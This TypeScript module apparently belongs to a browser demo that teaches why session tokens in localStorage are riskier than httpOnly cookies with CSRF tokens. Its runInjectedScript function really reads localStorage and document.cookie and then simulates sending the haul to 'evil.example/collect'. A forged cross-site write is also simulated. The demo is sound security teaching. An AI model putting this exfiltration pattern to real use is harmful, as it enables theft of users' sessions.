// A mock API and a simulated cookie jar, all in the browser.
//
// Be clear about what is real here:
//  • REAL: localStorage, document.cookie, and what an injected script can read from them.
//  • SIMULATED: the server, and the httpOnly cookie. JavaScript cannot create a real httpOnly cookie;
//    only a server's Set-Cookie header can. So the "browser cookie jar" below stands in for the part of the
//    browser that stores httpOnly cookies and attaches them to requests, out of reach of page scripts.
//    Cookies that are NOT httpOnly are also written to the real document.cookie, so scripts really can see them.
import { useSyncExternalStore } from 'react';
import { fakeFetch, timeline } from './shell/timeline';

export const TOKEN_KEY = 'sc_token';
export const SESSION_COOKIE = 'sc_session';
export const CSRF_COOKIE = 'sc_csrf';

interface JarCookie { value: string; httpOnly: boolean; sameSite: 'Lax' | 'Strict' }
const jar = new Map<string, JarCookie>();

// ── A version counter, so panels re-read storage after anything changes ─────────────────────────────
let version = 0;
const listeners = new Set<() => void>();
export const changed = () => { version += 1; listeners.forEach((l) => l()); };
export function useStorageVersion() {
  return useSyncExternalStore((l) => { listeners.add(l); return () => listeners.delete(l); }, () => version);
}

/** What the browser itself stores for this site (DevTools → Application → Cookies would show these). */
export function jarCookies() { return [...jar.entries()].map(([name, c]) => ({ name, ...c })); }

/** The browser handling a Set-Cookie header. */
function setCookie(name: string, value: string, opts: { httpOnly: boolean; sameSite?: 'Lax' | 'Strict' }) {
  jar.set(name, { value, httpOnly: opts.httpOnly, sameSite: opts.sameSite ?? 'Lax' });
  if (!opts.httpOnly) document.cookie = `${name}=${value}; path=/; SameSite=${opts.sameSite ?? 'Lax'}`;
}
function clearCookie(name: string) {
  jar.delete(name);
  document.cookie = `${name}=; path=/; max-age=0`;
}

const random = (bytes: number) => Array.from(crypto.getRandomValues(new Uint8Array(bytes)), (b) => b.toString(16).padStart(2, '0')).join('');

// ── Server state ────────────────────────────────────────────────────────────────────────────────────
const sessions = new Map<string, { user: string; csrf: string }>();
const ORDERS = [{ id: 'SC-1041', item: 'Cotton kurta, indigo', status: 'Delivered' }, { id: 'SC-1057', item: 'Assam tea, 250 g', status: 'Shipped' }];
type Orders = typeof ORDERS;
export class ApiError extends Error { constructor(public status: number, message: string) { super(message); } }

// ── Trap: the server hands the token to JavaScript ──────────────────────────────────────────────────
export function loginForToken(): Promise<{ token: string }> {
  return fakeFetch('POST /api/login → { token } in the body', 600, () => ({ token: `eyJhbGciOiJIUzI1NiJ9.${random(12)}.${random(8)}` }));
}
export function ordersWithBearer(token: string | null): Promise<Orders> {
  return fakeFetch(`GET /api/orders · Authorization: Bearer ${token ? token.slice(0, 10) + '…' : 'none'}`, 500, () => {
    if (!token) throw new ApiError(401, 'Not signed in');
    return ORDERS;
  });
}

// ── Pattern: the server sets cookies; the body carries no secret ────────────────────────────────────
export function loginWithCookie(): Promise<{ user: string }> {
  return fakeFetch('POST /api/login → Set-Cookie: sc_session (HttpOnly), sc_csrf', 600, () => {
    const sid = random(16);
    const csrf = random(12);
    sessions.set(sid, { user: 'Asha', csrf });
    setCookie(SESSION_COOKIE, sid, { httpOnly: true });       // the browser keeps it; scripts never see it
    setCookie(CSRF_COOKIE, csrf, { httpOnly: false });       // readable on purpose: the page echoes it in a header
    changed();
    return { user: 'Asha' };
  });
}

/** The session the browser would attach automatically (credentials: 'include'). */
const sessionFromJar = () => sessions.get(jar.get(SESSION_COOKIE)?.value ?? '');

export function ordersWithCookie(): Promise<Orders> {
  const has = jar.has(SESSION_COOKIE);
  return fakeFetch(`GET /api/orders · Cookie: ${has ? 'sc_session=… (sent by the browser)' : 'none'}`, 500, () => {
    if (!sessionFromJar()) throw new ApiError(401, 'Not signed in');
    return ORDERS;
  });
}

/** A write. Needs the session cookie AND an X-CSRF-Token header that matches the session. */
export function saveAddress(headers: Record<string, string>, from: 'shop' | 'other-site' = 'shop'): Promise<{ ok: true }> {
  const header = headers['X-CSRF-Token'];
  const label = from === 'shop'
    ? `POST /api/address · X-CSRF-Token: ${header ? header.slice(0, 6) + '…' : 'none'}`
    : 'POST /api/address from evil.example · cookie sent, no X-CSRF-Token';
  return fakeFetch(label, 500, () => {
    const session = sessionFromJar();
    if (!session) throw new ApiError(401, 'Not signed in');
    if (!header || header !== session.csrf) throw new ApiError(403, 'CSRF token missing or wrong');
    return { ok: true as const };
  });
}

export function logout() {
  const sid = jar.get(SESSION_COOKIE)?.value;
  if (sid) sessions.delete(sid);
  clearCookie(SESSION_COOKIE);
  clearCookie(CSRF_COOKIE);
  localStorage.removeItem(TOKEN_KEY);
  changed();
}

/** Reads a cookie the way page code (or an attacker's script) can: from document.cookie. */
export function readCookie(name: string): string | null {
  return document.cookie.split('; ').find((c) => c.startsWith(`${name}=`))?.slice(name.length + 1) ?? null;
}

// ── The injected script ─────────────────────────────────────────────────────────────────────────────
export interface Haul { token: string | null; cookies: string; sessionVisible: boolean }

/**
 * What a script injected into the page (an XSS bug, a compromised npm package, a rogue browser extension)
 * can read. These reads are REAL: they run against this page's actual localStorage and document.cookie.
 */
export async function runInjectedScript(): Promise<Haul> {
  timeline.mark('injected script runs');
  const token = localStorage.getItem(TOKEN_KEY);
  const cookies = document.cookie;
  const haul = { token, cookies, sessionVisible: cookies.includes(`${SESSION_COOKIE}=`) };
  await fakeFetch(`POST https://evil.example/collect · ${token ? 'token!' : cookies ? 'cookies only' : 'nothing'}`, 400, () => null);
  return haul;
}
